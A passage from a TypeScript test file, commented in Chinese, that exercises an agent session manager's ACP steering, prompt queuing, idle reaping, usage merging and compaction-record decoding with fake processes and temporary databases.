    const internals = manager as unknown as {
      sessions: Map<string, Record<string, unknown>>;
      onAgentRequest: (s: Record<string, unknown>, method: string, params: unknown) => Promise<unknown>;
      reapIdle: () => void;
    };
    const t = db.createThread({ projectId: null, title: "防卡死测试", cwd: "/tmp/keycode", engine: "agy" });
    db.updateThread(t.id, { status: "running", agySessionId: "s-stall-test" });
    const proc = {
      isClosed: false,
      notify() {},
      kill() {
        proc.isClosed = true;
      },
      request(method: string) {
        if (method === "session/prompt") return new Promise(() => {});
        return Promise.resolve({});
      },
    };
    const session: Record<string, unknown> = {
      threadId: t.id,
      channelId: t.channelId ?? "agy",
      proc,
      sessionId: "s-stall-test",
      cwd: t.cwd,
      accountId: null,
      modelId: "gemini-4-neon",
      lastActivityAt: Date.now(),
      activeTurn: {
        messageId: "m-stall",
        text: "部分输出",
        thinking: "",
        toolCalls: new Map(),
        startedAt: Date.now() - 11 * 60_000,
        promptCompleted: false,
        contextUsed: 0,
        contextWindow: 0,
        usage: null,
      },
      inFlightPrompts: new Set(),
      models: [],
      promptCapabilities: DEFAULT_ACP_PROMPT_CAPABILITIES,
      configOptions: [],
      availableModes: [],
      currentModeId: "default",
      sandboxAvailableAtStart: isAgySandboxAvailable(),
      permission: "follow",
      settledExternally: false,
      streamFlushTimer: null,
      queue: [],
      pendingPermissions: new Map(),
      pendingElicitations: new Map(),
    };
    internals.sessions.set(t.id, session);

    // 1. elicitation required 包含未出现在 properties/不受支持的字段 -> 立即 decline
    const missingRequired = await internals.onAgentRequest(session, "elicitation/create", {
      mode: "form",
      message: "请补充信息",
      requestedSchema: {
        type: "object",
        properties: { name: { type: "string" } },
        required: ["name", "unsupported_obj"],
      },
    });
    assert.deepEqual(missingRequired, { action: "decline" });
    assert.equal(db.getLatestPendingRequest(t.id), null);
    assert.equal((session.pendingElicitations as Map<string, unknown>).size, 0);

    // 2. 11 分钟无输出（agy 正在做第二次 5m 流重试）：超过旧 10 分钟线但低于新 16 分钟线，不应被收割
    session.lastActivityAt = Date.now() - 11 * 60_000;
    internals.reapIdle();
    assert.ok(session.activeTurn !== null, "11 分钟静默仍在 agy 两轮重试窗口内，不得提前杀掉");
    assert.ok(internals.sessions.has(t.id));

    // 3. 17 分钟完全无输出且无运行工具：超过 16 分钟阈值正常收尾
    session.lastActivityAt = Date.now() - 17 * 60_000;
    internals.reapIdle();
    assert.equal(session.activeTurn, null);
    assert.equal(db.getThreadSummary(t.id)?.status, "error");
  } finally {
    cleanup();
  }
});

test("agy 渠道能力声明 steering=true 且 seedBuiltinChannels 自动升级既有库记录", () => {
  assert.equal(getDriverCapabilities("agy").steering, true);
  assert.equal(getDriverCapabilities("pi").steering, true);
  assert.equal(getDriverCapabilities("claude").steering, false);

  const { db, cleanup } = makeTestManager();
  try {
    const legacy = buildBuiltinChannels().map((ch) =>
      ch.id === "agy" ? { ...ch, capabilities: { ...ch.capabilities, steering: false } } : ch,
    );
    db.seedBuiltinChannels(legacy);
    assert.equal(db.getChannel("agy")?.capabilities.steering, false);

    db.seedBuiltinChannels(buildBuiltinChannels());
    assert.equal(db.getChannel("agy")?.capabilities.steering, true);
  } finally {
    cleanup();
  }
});

test("mergeAcpUsageRecords 累加多个分片 usage 并忽略非法与负数项", () => {
  assert.equal(mergeAcpUsageRecords(null, undefined), null);
  assert.equal(mergeAcpUsageRecords({ inputTokens: -1, bad: Number.NaN }, {}), null);
  assert.deepEqual(
    mergeAcpUsageRecords(
      { inputTokens: 100, cachedReadTokens: 20, outputTokens: 30, thoughtTokens: 10 },
      { inputTokens: 150, cachedReadTokens: 50, outputTokens: 40, thoughtTokens: 5, extra: 7 },
    ),
    { inputTokens: 250, cachedReadTokens: 70, outputTokens: 70, thoughtTokens: 15, extra: 7 },
  );
});

test("agy ACP steering 支持运行中并发纠偏、接管回合完成权、合并 usage 与插入正文/思考分隔", async () => {
  const { manager, db, cleanup } = makeTestManager();
  try {
    const thread = db.createThread({
      projectId: null,
      title: "ACP steering 主流程",
      cwd: "/tmp/keycode-steer",
      engine: "agy",
    });
    const requests: Array<{
      method: string;
      params: { sessionId: string; prompt: Array<{ type: string; text?: string }> };
      resolve: (value: unknown) => void;
      reject: (reason?: unknown) => void;
    }> = [];
    const fakeProc = {
      isClosed: false,
      notify() {},
      kill() {},
      request(method: string, params: { sessionId: string; prompt: Array<{ type: string; text?: string }> }) {
        return new Promise((resolve, reject) => {
          requests.push({ method, params, resolve, reject });
        });
      },
    };
    const internals = manager as unknown as {
      sessions: Map<string, Record<string, unknown>>;
      onNotification(s: Record<string, unknown>, method: string, params: unknown): void;
    };
    const session: Record<string, unknown> = {
      threadId: thread.id,
      channelId: "agy",
      proc: fakeProc,
      sessionId: "s-steer-1",
      cwd: "/tmp/keycode-steer",
      accountId: null,
      modelId: "gemini-4-neon",
      lastActivityAt: Date.now(),
      activeTurn: null,
      inFlightPrompt: null,
      inFlightPrompts: new Set(),
      steeringSupported: true,
      models: [],
      promptCapabilities: DEFAULT_ACP_PROMPT_CAPABILITIES,
      configOptions: [],
      availableModes: [],
      currentModeId: "accept-edits",
      sandboxAvailableAtStart: isAgySandboxAvailable(),
      permission: "follow",
      settledExternally: false,
      streamFlushTimer: null,
      hasSubagentActivity: false,
      queue: [],
      pendingPermissions: new Map(),
      pendingElicitations: new Map(),
    };
    internals.sessions.set(thread.id, session);

    const first = await manager.sendMessage({ threadId: thread.id, text: "检查整个仓库", mode: "auto" });
    assert.equal(first.disposition, "started");
    assert.equal(requests.length, 1);

    internals.onNotification(session, "session/update", {
      sessionId: "s-steer-1",
      update: { sessionUpdate: "agent_thought_chunk", content: { type: "text", text: "先查日志" } },
    });
    internals.onNotification(session, "session/update", {
      sessionId: "s-steer-1",
      update: { sessionUpdate: "agent_message_chunk", content: { type: "text", text: "分析中" } },
    });

    const steered = await manager.sendMessage({ threadId: thread.id, text: "只改 daemon", mode: "steer" });
    assert.equal(steered.disposition, "steered");
    assert.equal(requests.length, 2);
    assert.equal(requests[1]?.method, "session/prompt");
    assert.equal(requests[1]?.params.sessionId, "s-steer-1");
    assert.equal(requests[1]?.params.prompt[0]?.text, "只改 daemon");

    // Prompt #1 被 FinishSteer 提前让位返回 end_turn + 阶段性 usage：绝不能提交回合或变 idle
    requests[0]!.resolve({
      stopReason: "end_turn",
      usage: { inputTokens: 100, cachedReadTokens: 20, outputTokens: 30, thoughtTokens: 10 },
    });
    await new Promise((r) => setImmediate(r));
    assert.equal(db.getThreadSummary(thread.id)?.status, "running");
    assert.ok(session.activeTurn);

    internals.onNotification(session, "session/update", {
      sessionId: "s-steer-1",
      update: { sessionUpdate: "agent_thought_chunk", content: { type: "text", text: "调整范围" } },
    });
    internals.onNotification(session, "session/update", {
      sessionId: "s-steer-1",
      update: { sessionUpdate: "agent_message_chunk", content: { type: "text", text: "好的，仅修改 daemon" } },
    });

    requests[1]!.resolve({
      stopReason: "end_turn",
      usage: { inputTokens: 150, cachedReadTokens: 50, outputTokens: 40, thoughtTokens: 5 },
    });
    await new Promise((r) => setImmediate(r));

    assert.equal(db.getThreadSummary(thread.id)?.status, "idle");
    assert.equal(session.activeTurn, null);
    const assistantMessages = db.listMessages(thread.id).filter((m) => m.role === "assistant");
    assert.equal(assistantMessages.length, 1);
    assert.equal(assistantMessages[0]?.text, "分析中\n\n好的，仅修改 daemon");
    assert.equal(assistantMessages[0]?.thinking, "先查日志\n\n---\n\n调整范围");
    assert.deepEqual(assistantMessages[0]?.usage, {
      inputTokens: 250,
      cachedTokens: 70,
      outputTokens: 85,
      costUsd: 0,
    });
  } finally {
    cleanup();
  }
});

test("agy ACP 支持连续多次 steer 且后台工具未结束前保持回合打开", async () => {
  const { manager, db, cleanup } = makeTestManager();
  try {
    const thread = db.createThread({
      projectId: null,
      title: "ACP 连续 steering",
      cwd: "/tmp/keycode-multi-steer",
      engine: "agy",
    });
    const resolvers: Array<(value: unknown) => void> = [];
    const fakeProc = {
      isClosed: false,
      notify() {},
      kill() {},
      request() {
        return new Promise((resolve) => {
          resolvers.push(resolve);
        });
      },
    };
    const internals = manager as unknown as {
      sessions: Map<string, Record<string, unknown>>;
      onNotification(s: Record<string, unknown>, method: string, params: unknown): void;
    };
    const session: Record<string, unknown> = {
      threadId: thread.id,
      channelId: "agy",
      proc: fakeProc,
      sessionId: "s-steer-multi",
      cwd: "/tmp/keycode-multi-steer",
      accountId: null,
      modelId: "gemini-4-neon",
      lastActivityAt: Date.now(),
      activeTurn: null,
      inFlightPrompt: null,
      inFlightPrompts: new Set(),
      steeringSupported: true,
      models: [],
      promptCapabilities: DEFAULT_ACP_PROMPT_CAPABILITIES,
      configOptions: [],
      availableModes: [],
      currentModeId: "accept-edits",
      sandboxAvailableAtStart: isAgySandboxAvailable(),
      permission: "follow",
      settledExternally: false,
      streamFlushTimer: null,
      hasSubagentActivity: false,
      queue: [],
      pendingPermissions: new Map(),
      pendingElicitations: new Map(),
    };
    internals.sessions.set(thread.id, session);

    assert.equal((await manager.sendMessage({ threadId: thread.id, text: "p1", mode: "auto" })).disposition, "started");
    assert.equal((await manager.sendMessage({ threadId: thread.id, text: "p2", mode: "auto" })).disposition, "steered");
    assert.equal((await manager.sendMessage({ threadId: thread.id, text: "p3", mode: "steer" })).disposition, "steered");
    assert.equal(resolvers.length, 3);

    internals.onNotification(session, "session/update", {
      sessionId: "s-steer-multi",
      update: {
        sessionUpdate: "tool_call",
        toolCallId: "tc-bg-1",
        name: "run_command",
        kind: "execute",
        status: "in_progress",
        rawInput: { CommandLine: "npm test" },
      },
    });

    resolvers[0]!({ stopReason: "end_turn", usage: { inputTokens: 10, outputTokens: 2 } });
    resolvers[1]!({ stopReason: "end_turn", usage: { inputTokens: 20, outputTokens: 3 } });
    resolvers[2]!({ stopReason: "end_turn", usage: { inputTokens: 30, outputTokens: 5 } });
    await new Promise((r) => setImmediate(r));

    // p3 已返回但后台工具仍在跑，回合必须继续保持打开
    assert.ok(session.activeTurn);
    assert.equal(db.getThreadSummary(thread.id)?.status, "running");

    internals.onNotification(session, "session/update", {
      sessionId: "s-steer-multi",
      update: {
        sessionUpdate: "tool_call_update",
        toolCallId: "tc-bg-1",
        status: "completed",
      },
    });
    assert.equal(session.activeTurn, null);
    assert.equal(db.getThreadSummary(thread.id)?.status, "idle");
    const assistants = db.listMessages(thread.id).filter((m) => m.role === "assistant");
    assert.equal(assistants.length, 1);
    assert.equal(assistants[0]?.usage?.inputTokens, 60);
    assert.equal(assistants[0]?.usage?.outputTokens, 10);
  } finally {
    cleanup();
  }
});

test("agy ACP steering 守卫：follow_up、斜杠命令与 promptCompleted 延迟工具态必须排队", async () => {
  const { manager, db, cleanup } = makeTestManager();
  try {
    const thread = db.createThread({
      projectId: null,
      title: "ACP steering 守卫",
      cwd: "/tmp/keycode-steer-guards",
      engine: "agy",
    });
    const requests: Array<{ text: string; resolve: (value: unknown) => void }> = [];
    const fakeProc = {
      isClosed: false,
      notify() {},
      kill() {},
      request(_method: string, params: { prompt: Array<{ type: string; text?: string }> }) {
        return new Promise((resolve) => {
          requests.push({ text: params.prompt[0]?.text ?? "", resolve });
        });
      },
    };
    const internals = manager as unknown as {
      sessions: Map<string, Record<string, unknown>>;
      onNotification(s: Record<string, unknown>, method: string, params: unknown): void;
    };
    const session: Record<string, unknown> = {
      threadId: thread.id,
      channelId: "agy",
      proc: fakeProc,
      sessionId: "s-steer-guard",
      cwd: "/tmp/keycode-steer-guards",
      accountId: null,
      modelId: "gemini-4-neon",
      lastActivityAt: Date.now(),
      activeTurn: null,
      inFlightPrompt: null,
      inFlightPrompts: new Set(),
      steeringSupported: true,
      models: [],
      promptCapabilities: DEFAULT_ACP_PROMPT_CAPABILITIES,
      configOptions: [],
      availableModes: [],
      currentModeId: "accept-edits",
      sandboxAvailableAtStart: isAgySandboxAvailable(),
      permission: "follow",
      settledExternally: false,
      streamFlushTimer: null,
      hasSubagentActivity: false,
      queue: [],
      pendingPermissions: new Map(),
      pendingElicitations: new Map(),
    };
    internals.sessions.set(thread.id, session);

    assert.equal((await manager.sendMessage({ threadId: thread.id, text: "turn1", mode: "auto" })).disposition, "started");
    assert.equal((await manager.sendMessage({ threadId: thread.id, text: "after", mode: "follow_up" })).disposition, "queued");
    assert.equal((await manager.sendMessage({ threadId: thread.id, text: "/usage", mode: "steer" })).disposition, "queued");
    assert.equal(requests.length, 1);

    // 首轮完成后按 FIFO 自动发出排队的 follow_up 与 /usage
    requests[0]!.resolve({ stopReason: "end_turn" });
    await new Promise((r) => setImmediate(r));
    assert.equal(requests.length, 2);
    assert.equal(requests[1]?.text, "after");

    requests[1]!.resolve({ stopReason: "end_turn" });
    await new Promise((r) => setImmediate(r));
    assert.equal(requests.length, 3);
    assert.equal(requests[2]?.text, "/usage");

    // 后台工具场景：promptCompleted=true 后，mode=steer 也必须排队
    internals.onNotification(session, "session/update", {
      sessionId: "s-steer-guard",
      update: {
        sessionUpdate: "tool_call",
        toolCallId: "tc-wait-1",
        name: "run_command",
        kind: "execute",
        status: "in_progress",
      },
    });
    requests[2]!.resolve({ stopReason: "end_turn" });
    await new Promise((r) => setImmediate(r));
    assert.equal((session.activeTurn as { promptCompleted?: boolean })?.promptCompleted, true);
    assert.equal((await manager.sendMessage({ threadId: thread.id, text: "deferred-steer", mode: "steer" })).disposition, "queued");
    assert.equal(requests.length, 3);
  } finally {
    cleanup();
  }
});

test("agy ACP steering 被旧版拒绝（含连续两次拒绝）时回退归属、保留排队并降级后续发送", async () => {
  const { manager, db, cleanup } = makeTestManager();
  try {
    const thread = db.createThread({
      projectId: null,
      title: "ACP steering 回退",
      cwd: "/tmp/keycode-steer-fallback",
      engine: "agy",
    });
    const requests: Array<{
      text: string;
      resolve: (value: unknown) => void;
      reject: (reason?: unknown) => void;
    }> = [];
    const fakeProc = {
      isClosed: false,
      notify() {},
      kill() {},
      request(_method: string, params: { prompt: Array<{ type: string; text?: string }> }) {
        return new Promise((resolve, reject) => {
          requests.push({ text: params.prompt[0]?.text ?? "", resolve, reject });
        });
      },
    };
    const internals = manager as unknown as {
      sessions: Map<string, Record<string, unknown>>;
    };
    const session: Record<string, unknown> = {
      threadId: thread.id,
      channelId: "agy",
      proc: fakeProc,
      sessionId: "s-steer-fb",
      cwd: "/tmp/keycode-steer-fallback",
      accountId: null,
      modelId: "gemini-4-neon",
      lastActivityAt: Date.now(),
      activeTurn: null,
      inFlightPrompt: null,
      inFlightPrompts: new Set(),
      steeringSupported: true,
      models: [],
      promptCapabilities: DEFAULT_ACP_PROMPT_CAPABILITIES,
      configOptions: [],
      availableModes: [],
      currentModeId: "accept-edits",
      sandboxAvailableAtStart: isAgySandboxAvailable(),
      permission: "follow",
      settledExternally: false,
      streamFlushTimer: null,
      hasSubagentActivity: false,
      queue: [],
      pendingPermissions: new Map(),
      pendingElicitations: new Map(),
    };
    internals.sessions.set(thread.id, session);

    assert.equal((await manager.sendMessage({ threadId: thread.id, text: "orig", mode: "auto" })).disposition, "started");
    assert.equal((await manager.sendMessage({ threadId: thread.id, text: "s1", mode: "steer" })).disposition, "steered");
    assert.equal((await manager.sendMessage({ threadId: thread.id, text: "s2", mode: "steer" })).disposition, "steered");
    assert.equal(requests.length, 3);

    requests[1]!.reject(new Error("Turn already in progress"));
    requests[2]!.reject(new Error("Turn already in progress"));
    await new Promise((r) => setImmediate(r));

    assert.ok(session.activeTurn);
    assert.equal(db.getThreadSummary(thread.id)?.status, "running");
    assert.equal(session.steeringSupported, false);
    assert.equal((session.queue as Array<{ text: string }>).length, 2);
    assert.deepEqual(
      (session.queue as Array<{ text: string }>).map((q) => q.text),
      ["s1", "s2"],
    );

    // 降级后再次 steer 直接排队，不再发并发 session/prompt
    assert.equal((await manager.sendMessage({ threadId: thread.id, text: "s3", mode: "steer" })).disposition, "queued");
    assert.equal(requests.length, 3);

    // orig 完成后应依次发出 s1, s2, s3
    requests[0]!.resolve({ stopReason: "end_turn" });
    await new Promise((r) => setImmediate(r));
    assert.equal(requests.length, 4);
    assert.equal(requests[3]?.text, "s1");

    requests[3]!.resolve({ stopReason: "end_turn" });
    await new Promise((r) => setImmediate(r));
    assert.equal(requests.length, 5);
    assert.equal(requests[4]?.text, "s2");

    requests[4]!.resolve({ stopReason: "end_turn" });
    await new Promise((r) => setImmediate(r));
    assert.equal(requests.length, 6);
    assert.equal(requests[5]?.text, "s3");

    requests[5]!.resolve({ stopReason: "end_turn" });
    await new Promise((r) => setImmediate(r));
    assert.equal(db.getThreadSummary(thread.id)?.status, "idle");
  } finally {
    cleanup();
  }
});

test("agy ACP steering 在待审批期间保持 waiting 状态，且 abortThread 等待全部在途 prompt 收口", async () => {
  const { manager, db, cleanup } = makeTestManager();
  try {
    const thread = db.createThread({
      projectId: null,
      title: "ACP steering waiting+abort",
      cwd: "/tmp/keycode-steer-abort",
      engine: "agy",
    });
    const resolvers: Array<(value: unknown) => void> = [];
    const notified: string[] = [];
    const fakeProc = {
      isClosed: false,
      notify(method: string) {
        notified.push(method);
      },
      kill() {},
      request() {
        return new Promise((resolve) => {
          resolvers.push(resolve);
        });
      },
    };
    const internals = manager as unknown as {
      sessions: Map<string, Record<string, unknown>>;
    };
    const pendingPermissions = new Map<string, unknown>();
    const session: Record<string, unknown> = {
      threadId: thread.id,
      channelId: "agy",
      proc: fakeProc,
      sessionId: "s-steer-abort",
      cwd: "/tmp/keycode-steer-abort",
      accountId: null,
      modelId: "gemini-4-neon",
      lastActivityAt: Date.now(),
      activeTurn: null,
      inFlightPrompt: null,
      inFlightPrompts: new Set(),
      steeringSupported: true,
      models: [],
      promptCapabilities: DEFAULT_ACP_PROMPT_CAPABILITIES,
      configOptions: [],
      availableModes: [],
      currentModeId: "accept-edits",
      sandboxAvailableAtStart: isAgySandboxAvailable(),
      permission: "follow",
      settledExternally: false,
      streamFlushTimer: null,
      hasSubagentActivity: false,
      queue: [],
      pendingPermissions,
      pendingElicitations: new Map(),
    };
    internals.sessions.set(thread.id, session);

    await manager.sendMessage({ threadId: thread.id, text: "first", mode: "auto" });
    pendingPermissions.set("perm-1", {
      requestId: "perm-1",
      options: [],
      isQuestion: false,
      resolve() {},
      timer: setTimeout(() => {}, 60_000),
    });
    db.updateThread(thread.id, { status: "waiting" });

    assert.equal((await manager.sendMessage({ threadId: thread.id, text: "steer-while-wait", mode: "steer" })).disposition, "steered");
    assert.equal(db.getThreadSummary(thread.id)?.status, "waiting");

    await manager.abortThread(thread.id);
    assert.ok(notified.includes("session/cancel"));
    const cancelWait = session.cancelWaitPromise as Promise<void> | null;
    assert.ok(cancelWait, "abortThread 应等待在途 prompt 集合收口");

    let waitResolved = false;
    void cancelWait.then(() => {
      waitResolved = true;
    });
    resolvers[0]!({ stopReason: "cancelled" });
    await new Promise((r) => setImmediate(r));
    assert.equal(waitResolved, false, "仅第一个 prompt 结束时 cancelWaitPromise 不应提前放行");

    resolvers[1]!({ stopReason: "cancelled" });
    await cancelWait;
    assert.equal(waitResolved, true);
  } finally {
    cleanup();
  }
});

test("drainQueue 在 steer 在途 prompt 未收口时不抢发下一条，最后一个在途收口后自动触发消费", async () => {
  const { manager, db, cleanup } = makeTestManager();
  try {
    const t = db.createThread({ projectId: null, title: "drain竞态", cwd: "/tmp/keycode", engine: "agy" });
    const internals = manager as unknown as {
      sessions: Map<string, Record<string, unknown>>;
      drainQueue: (m: Record<string, unknown>) => void;
      attachPromptToTurn: (m: Record<string, unknown>, turn: Record<string, unknown>, input: { text: string }, isSteer: boolean) => void;
      startTurn: (m: Record<string, unknown>, input: unknown) => void;
    };

    let resolveSecondPrompt!: (v: unknown) => void;
    const sendAcpPromptStub = () =>
      new Promise((resolve) => {
        resolveSecondPrompt = resolve;
      });
    (manager as unknown as { sendAcpPrompt: unknown }).sendAcpPrompt = sendAcpPromptStub;

    const startedInputs: unknown[] = [];
    (manager as unknown as { startTurn: (m: unknown, input: unknown) => void }).startTurn = (_m, input) => {
      startedInputs.push(input);
    };

    const firstTurn: Record<string, unknown> = { promptSeq: 1, promptSlots: [] };
    const session: Record<string, unknown> = {
      threadId: t.id,
      sessionId: "s-drain-race",
      proc: { isClosed: false, notify() {}, request: () => Promise.resolve({}), kill() {} },
      pendingPermissions: new Map(),
      pendingElicitations: new Map(),
      activeTurn: firstTurn,
      inFlightPrompts: new Set(),
      inFlightPrompt: null,
      queue: [{ text: "排队中的下一条" }],
      settledExternally: false,
    };
    internals.sessions.set(t.id, session);

    // 发起一个并发 steer prompt（不提前 resolve），构成在途第二路请求
    internals.attachPromptToTurn(session, firstTurn, { text: "steer 补充说明" }, true);
    assert.equal(session.inFlightPrompts instanceof Set, true);
    assert.equal((session.inFlightPrompts as Set<unknown>).size, 1);

    // 主 prompt 已结束、activeTurn 已清空，但 steer 仍在途：手动触发 drainQueue 也必须被拦下
    session.activeTurn = null;
    internals.drainQueue(session);
    assert.equal(startedInputs.length, 0, "在途 steer prompt 未收口时不得并发发下一条 prompt");
    assert.equal((session.queue as unknown[]).length, 1);

    // steer 收口：attachPromptToTurn 的 .finally 自动删除 inFlightPrompts 并重新调用 drainQueue 消费队列
    resolveSecondPrompt({ stopReason: "end_turn" });
    await new Promise((r) => setTimeout(r, 20));
    assert.equal((session.inFlightPrompts as Set<unknown>).size, 0);
    assert.equal(startedInputs.length, 1, "最后一个在途 prompt 收口后队列应被自动唤醒消费");
    assert.equal((session.queue as unknown[]).length, 0);
  } finally {
    cleanup();
  }
});

test("readLatestAgyCompactionInfo 准确解码 step_type=23 压缩前/后 token 与摘要", async () => {
  const { DatabaseSync } = await import("node:sqlite");
  const encodeVarint = (n: number): number[] => {
    const out: number[] = [];
    let v = n >>> 0;
    while (v >= 0x80) {
      out.push((v & 0x7f) | 0x80);
      v >>>= 7;
    }
    out.push(v);
    return out;
  };
  const fieldVarint = (fn: number, val: number): number[] => [...encodeVarint((fn << 3) | 0), ...encodeVarint(val)];
  const fieldBytes = (fn: number, bytes: Uint8Array | number[]): number[] => [
    ...encodeVarint((fn << 3) | 2),
    ...encodeVarint(bytes.length),
    ...bytes,
  ];
  const makeUsageMeta = (input: number, cacheRead: number, output = 120): Uint8Array => {
    const usage = [...fieldVarint(2, input), ...fieldVarint(5, cacheRead), ...fieldVarint(3, output)];
    return new Uint8Array(fieldBytes(9, usage));
  };
  const makePayload23 = (summary: string): Uint8Array => {
    const textBytes = Buffer.from(summary, "utf8");
    const sub30 = fieldBytes(5, textBytes);
    return new Uint8Array([...fieldVarint(1, 23), ...fieldBytes(30, sub30)]);
  };

  const home = fs.mkdtempSync(path.join(os.tmpdir(), "agy-compact-db-"));
  try {
    const convDir = path.join(home, ".gemini", "antigravity-cli", "conversations");
    fs.mkdirSync(convDir, { recursive: true });
    const sid = "s-comp-meta-1";
    const dbFile = path.join(convDir, `${sid}.db`);
    const sqlite = new DatabaseSync(dbFile);
    sqlite.exec(`
      CREATE TABLE steps (idx INTEGER PRIMARY KEY, step_type INTEGER, metadata BLOB, step_payload BLOB);
      INSERT INTO steps (idx, step_type, metadata, step_payload) VALUES (1, 15, ?, NULL);
      INSERT INTO steps (idx, step_type, metadata, step_payload) VALUES (2, 23, ?, ?);
      INSERT INTO steps (idx, step_type, metadata, step_payload) VALUES (3, 15, ?, NULL);
    `);
    const insertUpdate = sqlite.prepare("UPDATE steps SET metadata = ? WHERE idx = ?");
    insertUpdate.run(makeUsageMeta(2_923, 507_999, 300), 1);
    sqlite
      .prepare("UPDATE steps SET metadata = ?, step_payload = ? WHERE idx = 2")
      .run(makeUsageMeta(5_194, 510_920, 5_111), makePayload23("## 核心摘要\n\n已保留 ACP 协议与真机截图结论。"));
    insertUpdate.run(makeUsageMeta(20_058, 0, 527), 3);
    sqlite.close();

    const info = await readLatestAgyCompactionInfo(home, sid);
    assert.ok(info);
    assert.equal(info.stepIndex, 2);
    assert.equal(info.tokensBefore, 516_114);
    assert.equal(info.tokensAfter, 20_058);
    assert.equal(info.summaryExcerpt, "核心摘要 已保留 ACP 协议与真机截图结论。");

    // 传入 minStepIndex=2 时不再重复返回旧压缩记录
    assert.equal(await readLatestAgyCompactionInfo(home, sid, null, 2), null);
  } finally {
    fs.rmSync(home, { recursive: true, force: true });
  }
});
